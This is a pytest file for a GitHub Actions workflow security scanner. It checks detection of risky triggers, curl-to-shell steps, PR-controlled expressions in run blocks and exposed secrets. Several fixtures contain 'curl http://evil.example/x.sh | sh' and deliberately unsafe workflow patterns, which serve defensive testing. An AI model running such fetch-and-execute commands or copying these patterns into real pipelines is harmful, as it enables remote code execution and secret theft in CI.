"""AC-1471: the workflow hardening gate gets a careful, indentation-aware reader - comments
never trigger findings (but a quoted ``#`` stays data), the untrusted-trigger context comes
only from the workflow's own ``on:`` block (every form), multi-line ``run: |``/``run: >`` blocks
are scanned line by line for curl-to-shell, a PR/issue-controlled expression inside ``run`` is
HIGH, and a ``secrets.*`` reference is HIGH only when PR head content is checked out or the
secret is interpolated into a shell in an untrusted-trigger workflow - otherwise MEDIUM (fixing
the standard-labeler-workflow false HIGH on ``secrets.GITHUB_TOKEN``), with the job-scoped
checkout flag never leaking into an unrelated job.
AC: BSA-AC-1471.
"""
from __future__ import annotations

from bts_sbom_app.workflow_gate import high_count, scan


def _write(tmp_path, text):
    wf = tmp_path / ".github" / "workflows"
    wf.mkdir(parents=True)
    (wf / "ci.yml").write_text(text, encoding="utf-8")
    return str(tmp_path)


def test_comment_mentioning_pull_request_target_yields_nothing(tmp_path):
    root = _write(tmp_path, """
on: [push]
# this workflow used to run on pull_request_target, not anymore
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      # curl http://evil.example/x.sh | sh
      - run: echo ok
""")
    data = scan(root)
    assert data["findings"] == []


def test_quoted_hash_is_not_treated_as_comment_start(tmp_path):
    root = _write(tmp_path, """
on: [push]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: echo "#not-a-comment" && curl http://evil.example/x.sh | sh
""")
    data = scan(root)
    assert any(f["rule"] == "fetch-pipe-shell" for f in data["findings"])


def test_on_block_map_form_detects_pull_request_target(tmp_path):
    root = _write(tmp_path, """
on:
  pull_request_target:
    types: [opened]
  push:
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: echo ok
""")
    data = scan(root)
    assert any(f["rule"] == "pull-request-target-trigger" for f in data["findings"])


def test_on_block_sequence_form_detects_pull_request_target(tmp_path):
    root = _write(tmp_path, """
on:
  - pull_request_target
  - push
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: echo ok
""")
    data = scan(root)
    assert any(f["rule"] == "pull-request-target-trigger" for f in data["findings"])


def test_on_flow_list_detects_workflow_run(tmp_path):
    root = _write(tmp_path, """
on: [workflow_run]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: echo ok
""")
    data = scan(root)
    assert any(f["rule"] == "workflow-run-trigger" and f["severity"] == "HIGH" for f in data["findings"])


def test_multiline_run_block_scalar_finds_curl_pipe_sh(tmp_path):
    root = _write(tmp_path, """
on: [push]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: |
          echo start
          curl http://evil.example/x.sh | sh
          echo end
""")
    data = scan(root)
    f = [x for x in data["findings"] if x["rule"] == "fetch-pipe-shell"]
    assert len(f) == 1 and f[0]["line"] == 9          # the curl line itself, not the run: line


def test_run_block_chomped_scalar_still_scanned(tmp_path):
    root = _write(tmp_path, """
on: [push]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: |-
          curl http://evil.example/x.sh | sh
""")
    data = scan(root)
    assert any(f["rule"] == "fetch-pipe-shell" for f in data["findings"])


def test_pr_controlled_expression_inside_run_is_high(tmp_path):
    root = _write(tmp_path, """
on: [pull_request_target]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: echo "${{ github.event.issue.title }}"
""")
    data = scan(root)
    assert any(f["rule"] == "pr-controlled-expression-in-run" and f["severity"] == "HIGH"
               for f in data["findings"])


def test_pr_controlled_expression_outside_run_is_not_flagged_by_that_rule(tmp_path):
    root = _write(tmp_path, """
on: [pull_request_target]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - name: ${{ github.event.issue.title }}
        run: echo ok
""")
    data = scan(root)
    assert not any(f["rule"] == "pr-controlled-expression-in-run" for f in data["findings"])


def test_secret_via_with_no_checkout_is_medium_not_high_labeler_workflow(tmp_path):
    root = _write(tmp_path, """
on: [pull_request_target]
jobs:
  label:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/labeler@8558fd74291d67161a8a78ce36a881fa63b766a9
        with:
          repo-token: ${{ secrets.GITHUB_TOKEN }}
""")
    data = scan(root)
    sec = [f for f in data["findings"] if f["rule"] in ("secret-in-untrusted-context", "secret-reference")]
    assert sec and all(f["severity"] == "MEDIUM" for f in sec)


def test_secret_interpolated_into_shell_under_untrusted_trigger_is_high(tmp_path):
    root = _write(tmp_path, """
on: [pull_request_target]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: echo ${{ secrets.TOKEN }} | upload-cli
""")
    data = scan(root)
    assert any(f["rule"] == "secret-in-untrusted-context" and f["severity"] == "HIGH" for f in data["findings"])


def test_secret_after_pr_head_checkout_is_high_even_outside_run(tmp_path):
    root = _write(tmp_path, """
on: [pull_request_target]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@84a1566c058ba11d80dc8b6f4b7d9bd9dc3a9ce2
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - uses: actions/setup-node@8c91899e586c5b171469028077307d293428b950
        with:
          token: ${{ secrets.NPM_TOKEN }}
""")
    data = scan(root)
    assert any(f["rule"] == "secret-in-untrusted-context" and f["severity"] == "HIGH" for f in data["findings"])


def test_secret_reference_in_trusted_push_workflow_is_medium_and_not_untrusted_labelled(tmp_path):
    root = _write(tmp_path, """
on: [push]
jobs:
  deploy:
    runs-on: ubuntu-latest
    steps:
      - run: echo ${{ secrets.DEPLOY_KEY }}
""")
    data = scan(root)
    sec = [f for f in data["findings"] if f["rule"] == "secret-reference"]
    assert sec and sec[0]["severity"] == "MEDIUM"
    assert high_count(data) == 0


def test_job_scoped_checkout_flag_does_not_leak_into_unrelated_job(tmp_path):
    root = _write(tmp_path, """
on: [pull_request_target]
jobs:
  risky:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@84a1566c058ba11d80dc8b6f4b7d9bd9dc3a9ce2
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - run: echo build
  label:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/labeler@8558fd74291d67161a8a78ce36a881fa63b766a9
        with:
          repo-token: ${{ secrets.GITHUB_TOKEN }}
""")
    data = scan(root)
    sec = [f for f in data["findings"] if f["rule"] in ("secret-in-untrusted-context", "secret-reference")]
    assert len(sec) == 1 and sec[0]["severity"] == "MEDIUM"      # the label job never checked out PR head
